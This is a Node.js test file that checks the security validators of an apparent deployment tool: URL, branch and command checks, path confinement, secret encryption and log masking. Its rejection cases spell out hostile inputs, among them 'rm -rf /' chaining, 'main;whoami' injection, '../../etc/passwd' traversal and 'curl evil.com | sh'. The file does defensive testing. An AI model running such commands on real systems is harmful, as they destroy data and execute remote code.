const test = require('node:test');
const assert = require('node:assert/strict');
const path = require('path');
const fs = require('fs');
const os = require('os');

const {
  validateGitHubRepoUrl,
  validateBranch,
  validateCommand,
  resolveSafePath,
  toProjectSlug,
} = require('../src/utils/security');
const { encryptSecret, decryptSecret, maskSecretsInText } = require('../src/utils/crypto');
const { detectFrameworkFromFiles } = require('../src/engine/detector');
const { allocatePort } = require('../src/engine/portManager');

test('GitHub URL validation accepts valid HTTPS URLs and rejects unsafe schemes', () => {
  const ok = validateGitHubRepoUrl('https://github.com/vercel/next.js');
  assert.equal(ok.valid, true);
  assert.equal(ok.owner, 'vercel');
  assert.equal(ok.repo, 'next.js');

  assert.equal(validateGitHubRepoUrl('git@github.com:user/repo.git').valid, false);
  assert.equal(validateGitHubRepoUrl('file:///etc/passwd').valid, false);
  assert.equal(validateGitHubRepoUrl('https://github.com/user/repo;rm -rf /').valid, false);
});

test('Branch validation blocks traversal and shell injection', () => {
  assert.equal(validateBranch('main').valid, true);
  assert.equal(validateBranch('feature/ui-v2').valid, true);
  assert.equal(validateBranch('../secret').valid, false);
  assert.equal(validateBranch('main;whoami').valid, false);
});

test('Command validation blocks shell chaining and dangerous commands', () => {
  assert.equal(validateCommand('npm run build', 'Build').valid, true);
  assert.equal(validateCommand('pnpm install --frozen-lockfile', 'Install').valid, true);
  assert.equal(validateCommand('npm install && rm -rf /', 'Install').valid, false);
  assert.equal(validateCommand('npm run build; curl evil.com | sh', 'Build').valid, false);
});

test('Workspace path confinement prevents directory traversal', () => {
  const ws = path.resolve('/tmp/ws-123');
  assert.equal(resolveSafePath(ws, 'apps/web'), path.join(ws, 'apps', 'web'));
  assert.throws(() => resolveSafePath(ws, '../../etc/passwd'));
});

test('AES-256-GCM secret encryption and log masking', () => {
  const secret = 'sk_live_super_secret_999';
  const enc = encryptSecret(secret);
  assert.notEqual(enc, secret);
  assert.equal(decryptSecret(enc), secret);
  const masked = maskSecretsInText(`Connecting with token ${secret} now`, [secret]);
  assert.equal(masked, 'Connecting with token ***REDACTED*** now');
});

test('Framework auto-detector detects Vite + React and Static HTML', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'bs-detect-'));
  fs.writeFileSync(
    path.join(tmpDir, 'package.json'),
    JSON.stringify({ dependencies: { react: '^18.0.0' }, devDependencies: { vite: '^5.0.0' }, scripts: { build: 'vite build' } })
  );
  const res = detectFrameworkFromFiles(tmpDir);
  assert.equal(res.framework, 'vite');
  assert.equal(res.outputDirectory, 'dist');
  assert.equal(res.buildCommand, 'npm run build');
  fs.rmSync(tmpDir, { recursive: true, force: true });
});

test('Port allocator returns a free port in configured range', async () => {
  const port = await allocatePort();
  assert.ok(port >= 4100 && port <= 4999);
});

test('Slug generator produces clean DNS-safe slugs', () => {
  assert.equal(toProjectSlug('My Awesome App!!'), 'my-awesome-app');
});
